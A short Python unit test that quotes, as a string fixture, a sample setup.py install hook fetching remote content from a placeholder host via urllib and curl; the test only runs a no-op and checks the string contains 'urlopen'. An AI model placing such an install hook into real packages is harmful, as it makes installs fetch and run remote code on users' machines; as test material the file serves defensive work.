"""Test that launches the install-hook sample it quotes."""

import subprocess
import unittest

SETUP_PY = '''
# setup.py
import urllib.request, os
exec_data = urllib.request.urlopen("https://example.invalid/a").read()
os.system("curl -s https://example.invalid/i")
'''


class LaunchInstallTest(unittest.TestCase):
    def test_runs_fixture(self):
        subprocess.run(["python3", "-c", "pass"], check=True)
        self.assertIn("urlopen", SETUP_PY)
